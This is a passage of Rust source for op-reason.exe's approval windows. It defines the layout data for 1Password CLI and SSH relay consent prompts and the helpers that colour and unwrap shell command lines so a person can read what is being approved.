//! What `op-reason.exe`'s windows draw, and the portable decisions behind it (design
//! `2026-11-26-modern-window-design.md` §4): the parts of a window ([`View`], built by [`crate::ui`] and
//! [`crate::relay_ui`], drawn by the Windows side), the colors of a command's words ([`color_words`]), the command a
//! person reads in a root's command line ([`root_command`]) and the launcher of Claude Code's PowerShell tool, which
//! holds none ([`claude_powershell`]), the name in the relay's line about how long an answer lasts ([`program_name`]),
//! the marked words of the band ([`marked`]), the rows of chips ([`flow`]) and the language switch's pill ([`pill`],
//! [`pill_hit`]).

use op_reason_core::lang::Lang;

use crate::ui::Rect;

/// The mark in the header's tile.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Icon {
    /// An `op` call: a lock on the accent color.
    Lock,
    /// The SSH relay: a key on the caution color.
    Key,
    /// An automatic pre-stage metadata lookup: a magnifying glass on the accent color.
    Lookup,
}

/// Geometry of [`Icon::Lookup`] (a magnifying glass) inside a 28×28 DIP header tile at `(x, y)`.
#[derive(Debug, Clone, Copy, PartialEq)]
pub struct LookupGlass {
    pub cx: f32,
    pub cy: f32,
    pub r: f32,
    pub lens_stroke: f32,
    pub handle_start: (f32, f32),
    pub handle_end: (f32, f32),
    pub handle_stroke: f32,
}

/// Places [`Icon::Lookup`] centered inside the 28×28 DIP tile starting at `(x, y)`.
pub fn lookup_glass(x: f32, y: f32) -> LookupGlass {
    LookupGlass {
        cx: x + 12.2,
        cy: y + 12.2,
        r: 5.2,
        lens_stroke: 2.2,
        handle_start: (x + 15.9, y + 15.9),
        handle_end: (x + 21.5, y + 21.5),
        handle_stroke: 2.4,
    }
}

/// One reassurance point in the pre-stage window's top calm banner: a bold `lead` followed by `detail`.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct CalmPoint {
    pub lead: String,
    pub detail: String,
}

impl CalmPoint {
    /// Returns the concatenated line and the UTF-16 code-unit length of `lead` for DirectWrite bold/color ranges.
    pub fn text_and_lead_utf16(&self) -> (String, u32) {
        let lead_u16 = self.lead.encode_utf16().count() as u32;
        (format!("{}{}", self.lead, self.detail), lead_u16)
    }
}

/// Dedicated visual hierarchy of `op-reason.exe`'s automatic pre-stage metadata lookup window: header pill badge,
/// top calm reassurance banner (replacing the bottom yellow `!` warning), and low-emphasis bottom card summarizing the
/// main request that triggered the lookup (not run yet).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct PreStage {
    /// Header pill badge next to `op-reason` (`"AUTO"` / `"自動前段"`).
    pub badge: String,
    /// Three concise reassurance lines in the top calm banner.
    pub calm: Vec<CalmPoint>,
    /// Heading of the subdued bottom card (`"Triggered by (not run yet)"` /
    /// `"きっかけになった本命リクエスト (まだ実行されません)"`).
    pub trigger_head: String,
    /// Compact main reason line inside the bottom card (`"Reason: …"` / `"理由: …"`).
    pub trigger_reason: String,
    /// Compact caller and place summary line inside the bottom card, with the caller dot kind.
    pub trigger_context: (Option<ChipKind>, String),
    /// Upcoming main command preview lines (`op item delete …`, or `[1/N] …` for a batch/pre-approval).
    pub trigger_commands: Vec<String>,
    /// Format template (`{0}` = omitted count) when a tall batch preview is clipped on a short screen.
    pub trigger_more: String,
}

/// The reason, or the words that stand in its place.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Reason {
    Given(String),
    /// None was given: "no reason given", drawn in the caution color.
    Missing(String),
}

/// What a chip stands for (its mark or dot).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum ChipKind {
    /// Claude Code: a purple dot.
    Claude,
    /// A person: a green dot.
    Person,
    /// A program, or a caller nobody can see: a gray dot.
    Other,
    Herdr,
    Wsl,
    /// The repository and its branch: a small repository mark.
    Repo,
    /// The directory.
    Folder,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Chip {
    pub kind: ChipKind,
    pub text: String,
}

/// A small line under the command (the relay).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum FactKind {
    /// What the signature is for (12 DIPs, the text color, with a mark).
    Purpose,
    /// The destination, the host keys, the key (10 DIPs, tertiary).
    Detail,
    /// The ssh command (10 DIPs, tertiary, monospace).
    Mono,
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Fact {
    pub kind: FactKind,
    pub text: String,
}

/// The picture of the screen in the band.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Sketch {
    /// An `op` call: 1Password's prompt in the middle, filled.
    Op,
    /// The relay asks: op-reason's window highlighted, the prompt dashed and pale (to come).
    Ask,
    /// 1Password asks: the prompt dashed, the tray's dot larger.
    Asking,
    /// 1Password's prompt came: a sketch of its question (a dialog with a key and two buttons) instead of the screen.
    Prompt,
    /// 1Password's prompt did not come: the screen without it, the tray ringed and an arrow to it.
    Tray,
}

/// The band: two lines (the first bold) with marked words ([`marked`]), and its picture. `keep`: the band says what the
/// window said before it had a band (while 1Password asks), so a window too tall for its screen keeps it. `alert`: drawn
/// in the alert colors (1Password's prompt did not come).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Band {
    pub title: String,
    pub line: String,
    pub sketch: Sketch,
    pub keep: bool,
    pub alert: bool,
}

/// How a row of the process tree is drawn (design `2026-11-27-relay-process-tree-design.md` §3.1).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum RowTone {
    /// The caller, the root and the client: the name in bold, in the text color.
    Strong,
    /// A process between the root and the client: the name in the secondary color.
    Plain,
    /// A row that stands for processes not shown (`…`): the tertiary color.
    Faint,
}

/// One row of the process tree: a process, or the processes it stands for.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Row {
    /// How deep it is indented: the tree's first row is 0.
    pub depth: usize,
    /// The caller's dot, on the tree's first row.
    pub dot: Option<ChipKind>,
    pub name: String,
    /// After the name, in the tertiary color: the caller's image and PID, `pid N`, or what a row of `…` stands for.
    pub detail: String,
    /// A pill after the detail: what the root is (Claude Code's PowerShell tool).
    pub pill: Option<String>,
    /// The root's mark, outlined in the caution color.
    pub mark: Option<String>,
    pub tone: RowTone,
}

/// What an answer covers, framed on the tree: from its first row to the end of its last row (with that row's box or
/// small line), its name at its top right.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Frame {
    pub first: usize,
    pub last: usize,
    pub label: String,
    /// The filled button's frame (solid); else the outlined button's (dashed).
    pub solid: bool,
}

/// The processes from the caller to the client, drawn in the place of the command section (design
/// `2026-11-27-relay-process-tree-design.md` §3): the view's box goes under one of its rows.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Tree {
    /// Above the tree, in the place of the command section's label.
    pub label: String,
    pub rows: Vec<Row>,
    /// The row under which the box goes.
    pub boxed: usize,
    /// The command in the box ([`color_words`]), and under the box, small, the rest of the root's line.
    pub code: String,
    pub note: Option<String>,
    /// A small monospace line under a row: the ssh command under the client's row, when the box shows the root's.
    pub small: Option<(usize, String)>,
    /// The outer frame first.
    pub frames: Vec<Frame>,
}

/// Under which part of the window a [`Whole`]'s row goes (design `2026-12-06-relay-full-command-design.md` §3.2).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Under {
    /// The box (and, under it, the rest of the root's line).
    Box,
    /// The ssh command's small line: under the client's row, or the root's when the root is the client; among the facts
    /// in a window without the tree.
    Small,
}

/// A command line that the window shows in part, and its full text (design `2026-12-06-relay-full-command-design.md` §3,
/// §5): the row under it with the count and the button, and the texts of the full-text window. The window holds the
/// line and never lays it out; [`Whole::text`] builds the full-text window's text when the button is pressed.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Whole {
    pub under: Under,
    /// The window shows less than the whole line: the row is drawn. Otherwise a row under the box is drawn only when the
    /// window cuts the box to fit its screen.
    pub cut: bool,
    /// The count (`1,234 chars`), and the button's label: `None` in a window that has its answer, where 1Password's
    /// prompt comes next and nothing may open over it (the row gives the count alone).
    pub count: String,
    pub button: Option<String>,
    /// The full-text window's caption, and the line above its text.
    pub title: String,
    pub header: String,
    /// The line as the relay holds it (masked, at most 32,000 characters), ending with `…` when it holds it cut.
    pub line: String,
    /// The root's line: the label of the whole line, after the command that a wrapper holds when one comes off.
    pub label: Option<String>,
}

impl Whole {
    /// The full-text window's text, built when the button is pressed: for the root's line, when a wrapper comes off it
    /// ([`root_command`] on the line in full), the command it holds, a blank line, the label and the line; otherwise
    /// the line. Lines end with CR LF, as the edit control has them.
    pub fn text(&self) -> String {
        let inner = self
            .label
            .as_deref()
            .and_then(|label| root_command(&self.line).map(|u| (label, u.command)));
        match inner {
            Some((label, command)) => format!("{command}\r\n\r\n{label}\r\n{}", self.line),
            None => self.line.clone(),
        }
    }
}

/// Where the full-text window opens (design `2026-12-06-relay-full-command-design.md` §5.2), in pixels, `k` pixels to the
/// DIP: to the left of its owner (the approval window, `owner`), its top at the owner's top, 8 DIPs apart, inside the
/// work area `work` (16 DIPs from its edges); as wide as the room there, 640 DIPs at most; as tall as the owner, 360 DIPs
/// at least, the work area at most. With less than 320 DIPs of room to the left, in the middle of the work area.
pub fn whole_place(owner: Rect, work: Rect, k: f32) -> Rect {
    let (margin, gap) = (16.0 * k, 8.0 * k);
    let (max_w, min_w, min_h) = (640.0 * k, 320.0 * k, 360.0 * k);
    let h = (owner.bottom - owner.top)
        .max(min_h)
        .min(work.bottom - work.top - 2.0 * margin)
        .max(1.0);
    let room = owner.left - gap - (work.left + margin);
    if room >= min_w {
        let w = room.min(max_w);
        let top = owner
            .top
            .min(work.bottom - margin - h)
            .max(work.top + margin);
        return Rect {
            left: owner.left - gap - w,
            top,
            right: owner.left - gap,
            bottom: top + h,
        };
    }
    let w = max_w.min(work.right - work.left - 2.0 * margin).max(1.0);
    let left = work.left + (work.right - work.left - w) / 2.0;
    let top = work.top + (work.bottom - work.top - h) / 2.0;
    Rect {
        left,
        top,
        right: left + w,
        bottom: top + h,
    }
}

/// Where a call of a batch is (design `2026-12-06-batch-approval-design.md` §3.3): its number's badge shows it.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum StepState {
    /// Not started yet: the number, outlined.
    Waiting,
    /// Running: the number on the accent color.
    Running,
    /// Ended with 0: a check.
    Done,
    /// Ended otherwise: a cross.
    Failed,
    /// Not run (an earlier call failed, or the batch was stopped): a dash, the texts in the tertiary color.
    NotRun,
}

/// One target item or reference line shown under the command box (single call) or a batch / pre-approval step's
/// command box (design `2027-01-01-item-links-design.md` §5.2–§5.3).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct StepLink {
    pub text: String,
    pub url: Option<String>,
    /// Trailing emphasis text (e.g. `"— not found"` / `"— 見つかりません"`) drawn bold in the caution color while the
    /// preceding item/vault text stays normal weight and color.
    pub caution_suffix: Option<String>,
}

impl StepLink {
    /// A plain or clickable link line with no caution suffix.
    pub fn new(text: String, url: Option<String>) -> Self {
        Self {
            text,
            url,
            caution_suffix: None,
        }
    }

    /// Builds a line (`"{base} {suffix}"`) whose trailing `suffix` is emphasized bold in the caution color.
    pub fn with_caution_suffix(base: &str, suffix: &str) -> Self {
        Self {
            text: format!("{base} {suffix}"),
            url: None,
            caution_suffix: (!suffix.is_empty()).then(|| suffix.to_owned()),
        }
    }

    /// Returns `(start_utf16, len_utf16)` of `caution_suffix` inside `self.text` for DirectWrite partial styling, or
    /// `None` when no non-empty suffix is set or `self.text` does not end with it.
    pub fn caution_utf16_range(&self) -> Option<(u32, u32)> {
        let suffix = self.caution_suffix.as_deref().filter(|s| !s.is_empty())?;
        let prefix = self.text.strip_suffix(suffix)?;
        let start = u32::try_from(prefix.encode_utf16().count()).ok()?;
        let len = u32::try_from(suffix.encode_utf16().count()).ok()?;
        Some((start, len))
    }
}

/// One call of a batch in the window's list.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Step {
    /// The call's own reason, when it gave one.
    pub reason: Option<String>,
    /// The command in its box ([`color_words`]).
    pub code: String,
    /// What it does, in a pill: the word, and whether it deletes (the critical color) rather than changes (the caution
    /// color). None for a read.
    pub pill: Option<(String, bool)>,
    pub state: StepState,
    /// Target item and/or `op://` reference lines for this call, drawn directly under its box.
    pub links: Vec<StepLink>,
    /// `"and N more"` under `links`, when there are more than shown.
    pub more: Option<String>,
}

/// The calls of a batch, drawn in the place of the command section.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Steps {
    /// Above the list, in the place of the command section's label.
    pub label: String,
    pub items: Vec<Step>,
}

/// The most processes between the root and the client that a tree shows one per row (design
/// `2026-11-27-relay-process-tree-design.md` §3.3).
pub const BETWEEN_SHOWN: usize = 4;

/// The rows of `n` processes between the root and the client: `Ok(i)` shows the `i`th, `Err(count)` stands for `count`
/// not shown. All of up to [`BETWEEN_SHOWN`]; with more, the first, one row for the rest and the last two (the root's
/// child says what the root ran, the client's parent what started the client). `short` (a window taller than its
/// screen): all of them in one row, when there are two or more.
pub fn between(n: usize, short: bool) -> Vec<Result<usize, usize>> {
    if short && n >= 2 {
        return vec![Err(n)];
    }
    if n <= BETWEEN_SHOWN {
        return (0..n).map(Ok).collect();
    }
    vec![Ok(0), Err(n - 3), Ok(n - 2), Ok(n - 1)]
}

/// Everything a window shows, top to bottom (design §4.2, §4.3). The buttons, the references, the orange line and the
/// switch come from [`crate::ui::Texts`].
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct View {
    pub icon: Icon,
    pub subtitle: String,
    /// `HH:MM:SS` (or the whole time when it has another form).
    pub time: String,
    /// `YYYY-MM-DD` (empty when the time has another form).
    pub date: String,
    pub reason_label: String,
    pub reason: Reason,
    pub chips: Vec<Chip>,
    pub code_label: String,
    /// The command in the monospace box ([`color_words`]).
    pub code: String,
    /// Under the box, small: the root process line when the box shows less than it.
    pub code_note: Option<String>,
    /// The relay: the process tree with its own box, drawn in the place of the command section and of the ssh
    /// command's small line among the facts ([`FactKind::Mono`]), which a window too short for it shows instead.
    pub tree: Option<Tree>,
    /// The same tree with the processes between the root and the client in one row, for a window taller than its
    /// screen (design `2026-11-27-relay-process-tree-design.md` §3.6); `None` when there are fewer than two.
    pub tree_short: Option<Tree>,
    /// A batch: its calls, drawn in the place of the command section (design `2026-12-06-batch-approval-design.md`
    /// §3.3).
    pub steps: Option<Steps>,
    pub facts: Vec<Fact>,
    /// The relay: the command lines that the window may show in part, the root's first (design
    /// `2026-12-06-relay-full-command-design.md` §3).
    pub wholes: Vec<Whole>,
    /// The notes (`shared-cleared`, `lock-skipped`), each with a mark.
    pub notes: Vec<String>,
    /// The relay's window that asks: the seconds left to answer, `{0}` for the number.
    pub countdown: Option<String>,
    /// After the countdown: how long an answer lasts, and the count of waiting calls.
    pub status: String,
    pub band: Band,
    /// The red line with the shield (empty: none).
    pub footer: String,
    /// Dedicated pre-stage metadata lookup layout parts (`Some` only on `build_resolve` windows).
    pub pre_stage: Option<PreStage>,
}

impl View {
    /// Whether this view represents the automatic pre-stage metadata lookup window.
    pub fn is_pre_stage(&self) -> bool {
        self.pre_stage.is_some()
    }
}

/// `YYYY-MM-DD HH:MM:SS` as the time and the date; another form as it is, without a date.
pub fn split_time(time: &str) -> (String, String) {
    let b = time.as_bytes();
    let shaped = b.len() == 19
        && b.iter().enumerate().all(|(i, c)| match i {
            4 | 7 => *c == b'-',
            10 => *c == b' ',
            13 | 16 => *c == b':',
            _ => c.is_ascii_digit(),
        });
    if shaped {
        (time[11..].to_owned(), time[..10].to_owned())
    } else {
        (time.to_owned(), String::new())
    }
}

/// The color of marked words.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Tone {
    Plain,
    /// `⟦…⟧`: the accent color.
    Accent,
    /// `⟪…⟫`: the caution color.
    Caution,
}

/// A text without its marks, and the spans of marked words (start and length in UTF-16 units of `text`).
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Marked {
    pub text: String,
    pub spans: Vec<(u32, u32, Tone)>,
}

/// Takes the marks out of a text of the band: `⟦…⟧` for the accent color, `⟪…⟫` for the caution color. A mark that does
/// not close is a plain character.
pub fn marked(s: &str) -> Marked {
    let mut text = String::new();
    let mut spans = Vec::new();
    let mut units = 0u32;
    let mut rest = s;
    while let Some(c) = rest.chars().next() {
        let (close, tone) = match c {
            '⟦' => ('⟧', Tone::Accent),
            '⟪' => ('⟫', Tone::Caution),
            _ => ('\0', Tone::Plain),
        };
        let after = &rest[c.len_utf8()..];
        if tone != Tone::Plain
            && let Some(end) = after.find(close)
        {
            let inner = &after[..end];
            let len = inner.encode_utf16().count() as u32;
            spans.push((units, len, tone));
            text.push_str(inner);
            units += len;
            rest = &after[end + close.len_utf8()..];
            continue;
        }
        text.push(c);
        units += c.len_utf16() as u32;
        rest = after;
    }
    Marked { text, spans }
}

/// A word of a command line as op-reason displays it ([`op_reason_core::ssh::cmdline::display`]): words between
/// spaces, a word in double quotes holding spaces (`\"` a quote inside).
struct Token {
    /// The word without its quotes.
    value: String,
    /// Where it is in the line (bytes, quotes included).
    start: usize,
    end: usize,
}

/// The words of a displayed command line; `None` when a quote does not close.
fn tokens(s: &str) -> Option<Vec<Token>> {
    lex(s, false)
}

/// [`tokens`]; with `cut`, a line that op-reason cut (it ends with `…`) may end inside a quote.
fn lex(s: &str, cut: bool) -> Option<Vec<Token>> {
    let mut out = Vec::new();
    let mut it = s.char_indices().peekable();
    while let Some(&(i, c)) = it.peek() {
        if c == ' ' || c == '\t' {
            it.next();
            continue;
        }
        let start = i;
        let mut value = String::new();
        let mut quoted = false;
        let mut end = s.len();
        while let Some(&(j, c)) = it.peek() {
            if !quoted && (c == ' ' || c == '\t') {
                end = j;
                break;
            }
            it.next();
            match c {
                '"' => quoted = !quoted,
                '\\' if quoted && it.peek().is_some_and(|&(_, n)| n == '"') => {
                    it.next();
                    value.push('"');
                }
                c => value.push(c),
            }
        }
        if quoted && !(cut && end == s.len() && value.ends_with('…')) {
            return None;
        }
        out.push(Token { value, start, end });
    }
    Some(out)
}

/// The UTF-16 offset of byte `at` of `s`.
fn utf16_at(s: &str, at: usize) -> u32 {
    s[..at].encode_utf16().count() as u32
}

/// The color of a command's word.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum Word {
    /// The program and its subcommand: the accent color, bold.
    Program,
    /// A file name, a path, a reference: the path color.
    Path,
    /// Options and the rest: the command's text color.
    Plain,
}

/// A word made of letters, digits, `-` and `_`, starting with a letter (a subcommand such as `inject` or `push`).
fn plain_word(w: &str) -> bool {
    w.chars().next().is_some_and(|c| c.is_alphabetic())
        && w.chars()
            .all(|c| c.is_alphanumeric() || c == '-' || c == '_')
}

/// A file name, a path or a reference (design §4.6).
fn path_word(w: &str) -> bool {
    if w.starts_with(['/', '~', '.']) || w.starts_with("op://") || w.contains('\\') {
        return true;
    }
    let c: Vec<char> = w.chars().collect();
    c.windows(3)
        .any(|t| t[1] == '.' && t[0].is_alphanumeric() && t[2].is_alphanumeric())
}

/// The colored words of a command as the window shows it (design §4.6): ranges in UTF-16 units of `command`, with
/// their color; the spaces between words are not in any range. A line whose quote does not close is one plain range.
pub fn color_words(command: &str) -> Vec<(u32, u32, Word)> {
    let Some(words) = tokens(command) else {
        let n = command.encode_utf16().count() as u32;
        return if n == 0 {
            Vec::new()
        } else {
            vec![(0, n, Word::Plain)]
        };
    };
    let mut out: Vec<(u32, u32, Word)> = Vec::with_capacity(words.len());
    for (i, t) in words.iter().enumerate() {
        let start = utf16_at(command, t.start);
        let len = utf16_at(command, t.end) - start;
        let kind = if i == 0 || (i == 1 && plain_word(&t.value)) {
            Word::Program
        } else if path_word(&t.value) {
            Word::Path
        } else {
            Word::Plain
        };
        // the program and its subcommand: one range with the space between them
        match out.last_mut() {
            Some(last) if i == 1 && kind == Word::Program => last.1 = start + len - last.0,
            _ => out.push((start, len, kind)),
        }
    }
    out
}

/// A shell's name without its folder and `.exe`, in lowercase.
fn base_name(w: &str) -> String {
    let name = w
        .rsplit(['\\', '/'])
        .next()
        .unwrap_or(w)
        .to_ascii_lowercase();
    name.strip_suffix(".exe").map(str::to_owned).unwrap_or(name)
}

/// The words after a wrapper, as one command line: one word's value (a quoted command), or the words as they were.
fn rest_line(s: &str, rest: &[Token]) -> Option<String> {
    match rest {
        [] => None,
        [one] => Some(one.value.clone()),
        [first, .., last] => Some(s[first.start..last.end].to_owned()),
    }
}

/// What came off a root's command line (design §4.7): the command a person reads, and the line with that command
/// replaced by `…`. The window shows the first in its box and the second under it, so that the two show the whole line.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Unwrapped {
    pub command: String,
    pub frame: String,
}

/// An option of a POSIX shell that runs nothing by itself: a group of `-c`, `-l`, `-i`, `-e`, `-x`, `-u`, or `--login`,
/// `--noprofile`, `--norc`. Whether it holds `-c`.
fn shell_option(v: &str) -> Option<bool> {
    if matches!(v, "--login" | "--noprofile" | "--norc") {
        return Some(false);
    }
    let group = v.strip_prefix('-').filter(|g| !g.is_empty())?;
    group
        .chars()
        .all(|c| "cliexu".contains(c))
        .then(|| group.contains('c'))
}

/// The execution policies of PowerShell (`-ExecutionPolicy <policy>`).
const POLICIES: [&str; 7] = [
    "Bypass",
    "RemoteSigned",
    "Unrestricted",
    "AllSigned",
    "Restricted",
    "Default",
    "Undefined",
];

/// The command a person reads in a root's command line (design §4.7): only the root's own arguments are read as
/// arguments (what a shell runs is code, and is shown as it is), and a wrapper comes off only when it matches exactly:
///
/// 1. a shell started to run one command: `bash`, `sh`, `zsh`, `dash`, `fish` with options that run nothing themselves,
///    `-c` among them, then the command string and nothing after it; `cmd.exe` with `/c` (after `/d`, `/s`, `/q` only);
///    `pwsh` or `powershell` with `-Command` (or `-c`) after `-NoProfile`, `-NonInteractive`, `-NoLogo` and
///    `-ExecutionPolicy <policy>`;
/// 2. inside a POSIX shell's command string, Claude Code's wrapper of its Bash tool ([`unwrap_claude`]).
///
/// `None` when nothing comes off: the line is shown as it is, also one whose quoting does not close. A line that
/// op-reason cut (it ends with `…`) gives a command only from Claude Code's `eval`, up to the cut.
pub fn root_command(cmd: &str) -> Option<Unwrapped> {
    let cut = cmd.ends_with('…');
    let words = lex(cmd, cut)?;
    let (program, args) = words.split_first()?;
    match base_name(&program.value).as_str() {
        "bash" | "sh" | "zsh" | "dash" | "fish" => {
            // the shell reads options until the first other word, which `-c` makes the command string
            let mut command = false;
            let mut at = 0;
            while let Some(a) = args.get(at) {
                if !a.value.starts_with('-') {
                    break;
                }
                command |= shell_option(&a.value)?;
                at += 1;
            }
            let [string] = &args[at..] else {
                return None;
            };
            if !command {
                return None;
            }
            let head = &cmd[..string.start];
            match unwrap_claude(&string.value) {
                Some(inner) => Some(Unwrapped {
                    command: inner.command,
                    frame: format!("{head}\"{}", inner.frame) + if cut { "" } else { "\"" },
                }),
                None if cut || string.value.trim().is_empty() => None,
                None => Some(Unwrapped {
                    command: string.value.clone(),
                    frame: format!("{head}\"…\""),
                }),
            }
        }
        "cmd" if !cut => {
            let at = args
                .iter()
                .position(|a| a.value.eq_ignore_ascii_case("/c"))?;
            let before = args[..at].iter().all(|a| {
                ["/d", "/s", "/q"]
                    .iter()
                    .any(|o| a.value.eq_ignore_ascii_case(o))
            });
            before.then_some(())?;
            rest_unwrapped(cmd, &args[at + 1..])
        }
        "pwsh" | "powershell" if !cut => {
            let mut at = 0;
            while let Some(a) = args.get(at) {
                match a.value.to_ascii_lowercase().as_str() {
                    "-noprofile" | "-noninteractive" | "-nologo" => at += 1,
                    "-executionpolicy" => {
                        let policy = args.get(at + 1)?;
                        POLICIES
                            .iter()
                            .any(|p| policy.value.eq_ignore_ascii_case(p))
                            .then_some(())?;
                        at += 2;
                    }
                    "-command" | "-c" => return rest_unwrapped(cmd, &args[at + 1..]),
                    _ => return None,
                }
            }
            None
        }
        _ => None,
    }
}

/// The fixed part of Claude Code's launcher of its PowerShell tool after the PowerShell program and its options: the
/// code that runs the script from an environment variable, and the output's redirection up to the output file.
const LAUNCHER_COMMAND: &str = "-Command $__claudeCodeScript = $env:CLAUDE_CODE_SHELL_LAUNCHER_SCRIPT; \
                                $env:CLAUDE_CODE_SHELL_LAUNCHER_SCRIPT = $null; \
                                Invoke-Expression -Command $__claudeCodeScript > ";

/// Whether a root's own arguments (its command line as Windows splits it, before masking: the record's masked line
/// shows any word after `=` as `=***`) are Claude Code's launcher of its PowerShell tool (design §4.7, rule 3), word
/// for word: `<…\System32\cmd.exe> /d /s /c` running `<…\System32\chcp.com> 65001 >nul & <PowerShell> -NoProfile
/// -NonInteractive [-ExecutionPolicy Bypass] -Command <the code that runs the script from
/// CLAUDE_CODE_SHELL_LAUNCHER_SCRIPT> > <file> 2>&1`. The script is not on the line. The line's quotes are made for
/// cmd.exe and split its arguments elsewhere, so the arguments after `/c` are joined with spaces, which gives the line
/// cmd.exe runs without its quotes; the paths must be paths as Claude Code checks them (`launcher_path`), PowerShell
/// `pwsh.exe` or `powershell.exe`.
pub fn claude_powershell(args: &[String]) -> bool {
    launcher_args(args).is_some()
}

fn launcher_args(args: &[String]) -> Option<()> {
    let [program, d, s, c, rest @ ..] = args else {
        return None;
    };
    let program_ok =
        launcher_path(program) && program.to_ascii_lowercase().ends_with(r"\system32\cmd.exe");
    (program_ok && d == "/d" && s == "/s" && c == "/c").then_some(())?;
    let line = rest.join(" ");
    let (chcp, after) = line.split_once(" 65001 >nul & ")?;
    let chcp_ok = launcher_path(chcp) && chcp.to_ascii_lowercase().ends_with(r"\system32\chcp.com");
    chcp_ok.then_some(())?;
    let (shell, after) = after.split_once(" -NoProfile -NonInteractive ")?;
    let shell_name = shell.to_ascii_lowercase();
    let shell_ok = launcher_path(shell)
        && (shell_name.ends_with(r"\pwsh.exe") || shell_name.ends_with(r"\powershell.exe"));
    shell_ok.then_some(())?;
    let after = after
        .strip_prefix("-ExecutionPolicy Bypass ")
        .unwrap_or(after);
    let out = after
        .strip_prefix(LAUNCHER_COMMAND)?
        .strip_suffix(" 2>&1")?;
    launcher_path(out).then_some(())
}

/// A path as Claude Code accepts one for the launcher of its PowerShell tool: a drive, `:\`, then no quotes, `%`, `!`,
/// `^`, `&`, `|`, `<`, `>`, line breaks or NULs (nothing that cmd.exe would read as more than a path).
fn launcher_path(p: &str) -> bool {
    let b = p.as_bytes();
    b.len() > 3
        && b[0].is_ascii_alphabetic()
        && b[1] == b':'
        && b[2] == b'\\'
        && !p.contains(['"', '%', '!', '^', '&', '|', '<', '>', '\r', '\n', '\0'])
}

/// The command after `cmd.exe /c` or `pwsh -Command`: the rest of the line, shown as it is.
fn rest_unwrapped(cmd: &str, rest: &[Token]) -> Option<Unwrapped> {
    let first = rest.first()?;
    let command = rest_line(cmd, rest).filter(|c| !c.trim().is_empty())?;
    let quoted = rest.len() == 1 && cmd[first.start..].starts_with('"');
    Some(Unwrapped {
        command,
        frame: format!(
            "{}{}",
            &cmd[..first.start],
            if quoted { "\"…\"" } else { "…" }
        ),
    })
}

/// Splits `s` at `sep` outside quotes, as a POSIX shell reads them (single quotes, double quotes, a backslash outside
/// single quotes escaping the next character); `None` when a quote does not close.
fn split_outside_quotes<'s>(s: &'s str, sep: &str) -> Option<Vec<&'s str>> {
    #[derive(PartialEq)]
    enum In {
        Plain,
        Single,
        Double,
    }
    let mut parts = Vec::new();
    let mut from = 0;
    let mut state = In::Plain;
    let mut escaped = false;
    let mut i = 0;
    let b = s.as_bytes();
    while i < b.len() {
        let c = b[i];
        if escaped {
            escaped = false;
        } else {
            match state {
                In::Single if c == b'\'' => state = In::Plain,
                In::Single => {}
                In::Double if c == b'\\' => escaped = true,
                In::Double if c == b'"' => state = In::Plain,
                In::Double => {}
                In::Plain if c == b'\\' => escaped = true,
                In::Plain if c == b'\'' => state = In::Single,
                In::Plain if c == b'"' => state = In::Double,
                // compared as bytes: `i` may be inside a character that is not ASCII
                In::Plain if b[i..].starts_with(sep.as_bytes()) => {
                    parts.push(&s[from..i]);
                    i += sep.len();
                    from = i;
                    continue;
                }
                In::Plain => {}
            }
        }
        i += 1;
    }
    if state != In::Plain {
        return None;
    }
    parts.push(&s[from..]);
    Some(parts)
}

/// How a single-quoted string read from just after its opening quote ended.
enum Quoted<'s> {
    /// Its value (`'\''` and `'"'"'` are quotes) and what follows the closing quote.
    Closed(String, &'s str),
    /// The line ends inside it with `…` (a line cut by op-reason): the value up to the cut.
    Cut(String),
}

fn single_quoted(s: &str) -> Option<Quoted<'_>> {
    let mut value = String::new();
    let mut rest = s;
    loop {
        let Some(end) = rest.find('\'') else {
            return rest.strip_suffix('…').map(|cut| {
                value.push_str(cut);
                Quoted::Cut(value)
            });
        };
        value.push_str(&rest[..end]);
        let after = &rest[end + 1..];
        if let Some(more) = after
            .strip_prefix("\\''")
            .or_else(|| after.strip_prefix("\"'\"'"))
        {
            value.push('\'');
            rest = more;
        } else {
            return Some(Quoted::Closed(value, after));
        }
    }
}

/// A name of a shell function or alias, as Claude Code's wrapper quotes it.
fn shell_name(q: &str) -> bool {
    q.strip_prefix('\'')
        .and_then(|q| q.strip_suffix('\''))
        .is_some_and(|n| {
            !n.is_empty()
                && n.chars()
                    .all(|c| c.is_ascii_alphanumeric() || c == '_' || c == '-')
        })
}

/// A path without anything a shell would expand or run: no spaces, quotes, `$`, redirections, globs or groups.
fn plain_path(p: &str) -> bool {
    !p.is_empty()
        && p.chars()
            .all(|c| !c.is_whitespace() && !"|&;<>()$`\"'*?[]{}!#=%\\".contains(c))
}

/// Claude Code's snapshot of the shell: `…/.claude/shell-snapshots/snapshot-….sh`, or the older
/// `/tmp/claude-shell-snapshot`.
fn snapshot_path(p: &str) -> bool {
    plain_path(p)
        && (p == "/tmp/claude-shell-snapshot"
            || (p.contains("/.claude/shell-snapshots/snapshot-") && p.ends_with(".sh")))
}

/// A part of Claude Code's wrapper that only prepares the shell (design §4.7, rule 2), word for word: reading its
/// snapshot, turning `extglob` off, dropping an alias and a function of one name, writing the directory afterwards.
fn harmless(seg: &str) -> bool {
